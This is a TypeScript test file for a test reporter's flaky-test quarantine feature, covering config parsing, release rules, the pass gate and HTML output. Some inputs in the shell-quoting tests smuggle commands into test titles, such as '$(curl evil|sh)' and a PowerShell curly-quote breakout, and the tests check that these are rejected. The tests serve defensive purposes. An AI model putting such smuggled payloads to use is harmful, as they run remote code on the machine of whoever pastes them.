import { PASSED } from './fakes.js';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { isTestId, parseQuarantine, quarantineReport, serializeQuarantine, shellArg, shouldPass, type QuarantineEntry } from '../src/quarantine.js';
import { flakeScores } from '../src/analyze.js';
import { renderHtml } from '../src/html.js';
import type { Outcome, RunRecord, TestRecord } from '../src/types.js';

// M4-S02: quarantine. A known-flaky test is listed in .playnium/quarantine.json by a human; the
// reporter counts its failure apart, suggests candidates and says when one can be released.

const ID = 'p::a.spec.ts::flaky one';
const OTHER = 'p::a.spec.ts::steady';
const rec = (outcome: Outcome, id = ID, extra: Partial<TestRecord> = {}): TestRecord => ({
  id, title: id.split('::')[2]!, file: 'a.spec.ts', project: 'p', outcome,
  attempts: outcome === 'flaky' ? ['failed', 'passed'] : [outcome === 'expected' ? 'passed' : outcome === 'skipped' ? 'skipped' : 'failed'],
  durationMs: 1, errorSignature: outcome === 'unexpected' ? 'boom' : null, errorHead: outcome === 'unexpected' ? 'boom' : null,
  ...extra,
});
let n = 0;
const run = (...tests: TestRecord[]): RunRecord => ({
  runId: `r${n++}`, startedAt: '2026-12-08T00:00:00.000Z', durationMs: 1, git: { sha: 'abc', dirty: false },
  totals: { passed: 0, failed: 0, flaky: 0, skipped: 0 }, tests,
});
const entry: QuarantineEntry = { since: '2026-12-01T00:00:00.000Z', reason: 'float rounding, PAY-123', owner: 'payments' };
const entries = (...ids: string[]) => new Map(ids.map((id) => [id, entry]));
const runsOf = (outcomes: Outcome[]) => outcomes.map((o) => run(rec(o), rec('expected', OTHER)));

test('parse: a valid file', () => {
  const { entries: e, error } = parseQuarantine(JSON.stringify({ [ID]: entry, [OTHER]: { since: '2026-12-02T00:00:00.000Z', reason: 'r' } }));
  assert.equal(error, undefined);
  assert.deepEqual([...e.keys()], [ID, OTHER]);
  assert.deepEqual(e.get(OTHER), { since: '2026-12-02T00:00:00.000Z', reason: 'r' });
});

test('parse: anything malformed quarantines nothing and says why (fails closed)', () => {
  for (const [text, why] of [
    ['{', /not valid JSON/],
    ['[]', /an object/],
    ['null', /an object/],
    [JSON.stringify({ [ID]: { since: '2026-12-01T00:00:00.000Z' } }), /reason/],
    [JSON.stringify({ [ID]: { since: 'yesterday', reason: 'r' } }), /since/],
    [JSON.stringify({ [ID]: { since: '2026-12-01T00:00:00.000Z', reason: '  ' } }), /reason/],
    [JSON.stringify({ [ID]: { since: '2026-12-01T00:00:00.000Z', reason: 'r', owner: 7 } }), /owner/],
    [JSON.stringify({ 'not an id': entry }), /not a test id/],
  ] as const) {
    const { entries: e, error } = parseQuarantine(text);
    assert.equal(e.size, 0, text);
    assert.match(error ?? '', why, text);
  }
});

test('parse: a "__proto__" key is an entry like any other, not a prototype', () => {
  const { entries: e, error } = parseQuarantine(`{"__proto__::a.spec.ts::t": ${JSON.stringify(entry)}}`);
  assert.equal(error, undefined);
  assert.equal(e.size, 1);
  assert.equal(({} as Record<string, unknown>).since, undefined);
});

test('serialize: keys sorted, fixed field order, 2-space indent, trailing newline; a round trip is byte-stable', () => {
  const e = new Map<string, QuarantineEntry>([[OTHER, { owner: 'o', reason: 'r2', since: '2026-12-02T00:00:00.000Z' } as QuarantineEntry], [ID, entry]]);
  const text = serializeQuarantine(e);
  assert.equal(text, `{\n  "${ID}": {\n    "since": "2026-12-01T00:00:00.000Z",\n    "reason": "float rounding, PAY-123",\n    "owner": "payments"\n  },\n  "${OTHER}": {\n    "since": "2026-12-02T00:00:00.000Z",\n    "reason": "r2",\n    "owner": "o"\n  }\n}\n`);
  assert.equal(serializeQuarantine(parseQuarantine(text).entries), text);
  assert.equal(serializeQuarantine(new Map()), '{}\n');
});

test('ready to release: exactly 10 passing runs in a row, not 9, not with a failure among the last 10', () => {
  const ready = (outcomes: Outcome[]) => quarantineReport(runsOf(outcomes), entries(ID), []).readyToRelease;
  assert.deepEqual(ready(Array(10).fill('expected')), [ID]);
  assert.deepEqual(ready(Array(9).fill('expected')), []);
  assert.deepEqual(ready(['unexpected', ...Array(10).fill('expected')]), [ID]);
  assert.deepEqual(ready([...Array(9).fill('expected'), 'unexpected', 'expected']), []);
  // A retry-to-pass is not a clean pass.
  assert.deepEqual(ready([...Array(9).fill('expected'), 'flaky']), []);
  // A run where it was skipped is no run of it: it neither counts nor breaks the streak.
  assert.deepEqual(ready([...Array(5).fill('expected'), 'skipped', ...Array(5).fill('expected')]), [ID]);
});

test('ready to release: every --repeat-each repetition of a run must pass', () => {
  const rep = (i: number, o: Outcome) => rec(o, ID, { repeatEachIndex: i });
  const runs = Array.from({ length: 10 }, (_, i) => run(rep(0, 'expected'), rep(1, i === 9 ? 'unexpected' : 'expected')));
  assert.deepEqual(quarantineReport(runs, entries(ID), []).readyToRelease, []);
});

test('the report entry carries since, reason, owner, the last-10 trend and this run\'s outcome', () => {
  const runs = runsOf([...Array(5).fill('expected'), 'unexpected', ...Array(5).fill('expected'), 'unexpected']);
  const [e] = quarantineReport(runs, entries(ID), []).entries;
  assert.deepEqual({ ...e }, { id: ID, title: 'flaky one', file: 'a.spec.ts', project: 'p', since: entry.since, reason: entry.reason, owner: entry.owner, trend: '✓✓✓✓✓✗✓✓✓✓✓✗'.slice(-10), thisRun: 'unexpected', ready: false });
});

test('failed: quarantined tests that failed in the latest run, an infrastructure failure included', () => {
  assert.deepEqual(quarantineReport(runsOf(['expected', 'unexpected']), entries(ID), []).failed, [ID]);
  assert.deepEqual(quarantineReport(runsOf(['unexpected', 'expected']), entries(ID), []).failed, []);
  const infra = [run(rec('expected')), run(rec('unexpected', ID, { category: 'infra' }))];
  assert.deepEqual(quarantineReport(infra, entries(ID), []).failed, [ID]);
});

test('ready to release counts only runs since it was quarantined', () => {
  const at = (day: number, o: Outcome): RunRecord => ({ ...run(rec(o)), startedAt: `2026-11-${String(day).padStart(2, '0')}T00:00:00.000Z` });
  const runs = Array.from({ length: 12 }, (_, i) => at(i + 1, 'expected'));
  const since = (iso: string) => new Map([[ID, { ...entry, since: iso }]]);
  assert.deepEqual(quarantineReport(runs, since('2026-11-03T00:00:00.000Z'), []).readyToRelease, [ID], '10 runs on or after since');
  assert.deepEqual(quarantineReport(runs, since('2026-11-04T00:00:00.000Z'), []).readyToRelease, [], 'only 9 since');
  assert.equal(quarantineReport(runs, since('2026-11-04T00:00:00.000Z'), []).entries[0]!.trend, '✓✓✓✓✓✓✓✓✓✓', 'the trend still shows the last 10 runs');
});

test('shellArg: double quotes only when nothing inside would be expanded by a shell', () => {
  assert.equal(shellArg(ID), `"${ID}"`);
  assert.equal(shellArg('chromium::a.spec.ts::cart › applies 10% coupon'), null, 'cmd.exe %VAR%');
  // PowerShell reads U+201C-U+201E as double quotes: a title can close the quoting.
  assert.equal(shellArg('p::a.spec.ts::x \u201d; Write-Output INJECTED; Write-Output \u201c'), null, 'curly quotes');
  assert.equal(shellArg('p::a.spec.ts::x \u201e y'), null, 'low curly quote');
  assert.equal(shellArg('p::a.spec.ts::csi \u009b31m'), null, 'C1 control');
  // Titles in other scripts, and the separators history writes, stay pasteable.
  assert.equal(shellArg('chromium::kasse.spec.ts::Kasse › Gutschein für Bücher (10 €)'), '"chromium::kasse.spec.ts::Kasse › Gutschein für Bücher (10 €)"');
  assert.equal(shellArg('p::カート.spec.ts::合計を表示する'), '"p::カート.spec.ts::合計を表示する"');
  for (const bad of ['p::a.ts::price $(curl x|sh)', 'p::a.ts::`id`', 'p::a.ts::say "hi"', 'p::a.ts::back\\slash', 'p::a.ts::wow!', 'p::a.ts::line\nbreak', 'p::a.ts::\u001b[31mred']) {
    assert.equal(shellArg(bad), null, bad);
  }
});

test('isTestId: project::file::title, no control characters', () => {
  assert.equal(isTestId(ID), true);
  assert.equal(isTestId('::a.spec.ts::t'), true);
  assert.equal(isTestId('applies coupon'), false);
  assert.equal(isTestId('p::a.spec.ts::t\u001b[2J'), false);
  assert.equal(isTestId('p::a.spec.ts::t\u009b2J'), false, 'C1 CSI');
});

test('suggested: score >= 0.3 over >= 5 runs, never a test already quarantined', () => {
  const flipping = (k: number): Outcome[] => Array.from({ length: k }, (_, i) => (i % 2 ? 'unexpected' : 'expected'));
  const suggested = (outcomes: Outcome[], q = entries()) => {
    const runs = runsOf(outcomes);
    return quarantineReport(runs, q, flakeScores(runs)).suggested.map((s) => s.id);
  };
  assert.deepEqual(suggested(flipping(5)), [ID]);
  assert.deepEqual(suggested(flipping(4)), []);
  assert.deepEqual(suggested(flipping(5), entries(ID)), []);
  // One flip in 5 runs: 0.2.
  assert.deepEqual(suggested(['expected', 'expected', 'expected', 'expected', 'unexpected']), []);
});

test('unknown: entries for ids no run in the window has (renamed or deleted tests)', () => {
  const r = quarantineReport(runsOf(['expected']), entries(ID, 'p::gone.spec.ts::renamed'), []);
  assert.deepEqual(r.unknown, ['p::gone.spec.ts::renamed']);
  assert.deepEqual(r.entries.map((e) => e.id), [ID]);
});

test('shouldPass: only a failed run whose every failure is quarantined', () => {
  const q = entries(ID);
  const base = { status: 'failed' as const, gate: true, quarantined: q, tests: [rec('unexpected'), rec('expected', OTHER)], failOnFlakyTests: false, globalErrors: 0, didNotRun: 0, vetoed: new Map<TestRecord, string>() };
  assert.equal(shouldPass(base), true);
  assert.equal(shouldPass({ ...base, gate: false }), false, 'gate: false');
  assert.equal(shouldPass({ ...base, status: 'passed' }), false, 'already passed');
  assert.equal(shouldPass({ ...base, status: 'interrupted' }), false, 'interrupted keeps its status');
  assert.equal(shouldPass({ ...base, status: 'timedout' }), false, 'global timeout keeps its status');
  assert.equal(shouldPass({ ...base, globalErrors: 1 }), false, 'an error outside any test');
  assert.equal(shouldPass({ ...base, vetoed: new Map([[base.tests[0]!, 'infrastructure failure']]) }), false, 'a failure an entry does not cover (M4-S11)');
  assert.equal(shouldPass({ ...base, didNotRun: 1 }), false, 'a test did not run (serial group, beforeAll, dependent project, max failures)');
  assert.equal(shouldPass({ ...base, tests: [rec('unexpected'), rec('unexpected', OTHER)] }), false, 'a failure not quarantined');
  assert.equal(shouldPass({ ...base, tests: [rec('expected'), rec('expected', OTHER)] }), false, 'failed for no test: not ours to flip');
  assert.equal(shouldPass({ ...base, quarantined: entries() }), false, 'nothing quarantined');
  assert.equal(shouldPass({ ...base, tests: [rec('unexpected'), rec('flaky', OTHER)], failOnFlakyTests: true }), false, 'failOnFlakyTests and a flaky test not quarantined');
  assert.equal(shouldPass({ ...base, tests: [rec('unexpected'), rec('flaky', OTHER)], failOnFlakyTests: false }), true, 'a flaky test does not fail the run by default');
  assert.equal(shouldPass({ ...base, tests: [rec('flaky')], failOnFlakyTests: true }), true, 'failOnFlakyTests and the flaky test is quarantined');
});

test('html: a Quarantine section with since, reason, owner, trend, ready to release and suggestions', () => {
  const runs = runsOf(Array(10).fill('expected'));
  const flipRuns = [...runs, ...runsOf(['unexpected'])];
  const scores = flakeScores(flipRuns);
  const report = quarantineReport(runs, entries(ID, 'p::gone.spec.ts::renamed'), scores);
  const html = renderHtml({ decision: PASSED, latest: runs[runs.length - 1]!, runs, scores, clusters: [], passRates: [], quarantine: report });
  assert.match(html, /<h2>Quarantine<\/h2>/);
  assert.match(html, /2026-12-01/);
  assert.match(html, /float rounding, PAY-123/);
  assert.match(html, /payments/);
  assert.match(html, /✓✓✓✓✓✓✓✓✓✓/);
  assert.match(html, /ready to release/);
  assert.match(html, /p::gone\.spec\.ts::renamed/);
  assert.doesNotMatch(renderHtml({ decision: PASSED, latest: runs[0]!, runs, scores: [], clusters: [], passRates: [] }), /<h2>Quarantine<\/h2>/, 'no section without entries or suggestions');
});

test('html: a quarantined failure stays in the failed list, tagged; a suggestion with an unsafe id gets no command', () => {
  const unsafe = 'p::a.spec.ts::price $(curl evil|sh)';
  const runs = runsOf(['expected', 'unexpected']);
  const scores = flakeScores([...runsOf(['expected', 'unexpected', 'expected', 'unexpected', 'expected']).map((r) => ({ ...r, tests: r.tests.map((t) => (t.id === ID ? { ...t, id: unsafe } : t)) }))]);
  const html = renderHtml({ decision: PASSED, latest: runs[1]!, runs, scores, clusters: [], passRates: [], quarantine: quarantineReport(runs, entries(ID), scores) });
  assert.match(html, /flaky one <b class="warn">quarantined<\/b>/);
  assert.doesNotMatch(html, /quarantine add .*curl/);
  assert.match(html, /quote the id for your shell/);
});

test('html: a suggested test shows the command that quarantines it', () => {
  const runs = runsOf(['expected', 'unexpected', 'expected', 'unexpected', 'expected']);
  const scores = flakeScores(runs);
  const html = renderHtml({ decision: PASSED, latest: runs[runs.length - 1]!, runs, scores, clusters: [], passRates: [], quarantine: quarantineReport(runs, entries(), scores) });
  assert.match(html, /Suggested for quarantine/);
  assert.match(html, /pnpm exec playnium quarantine add &quot;p::a\.spec\.ts::flaky one&quot; --reason/);
});
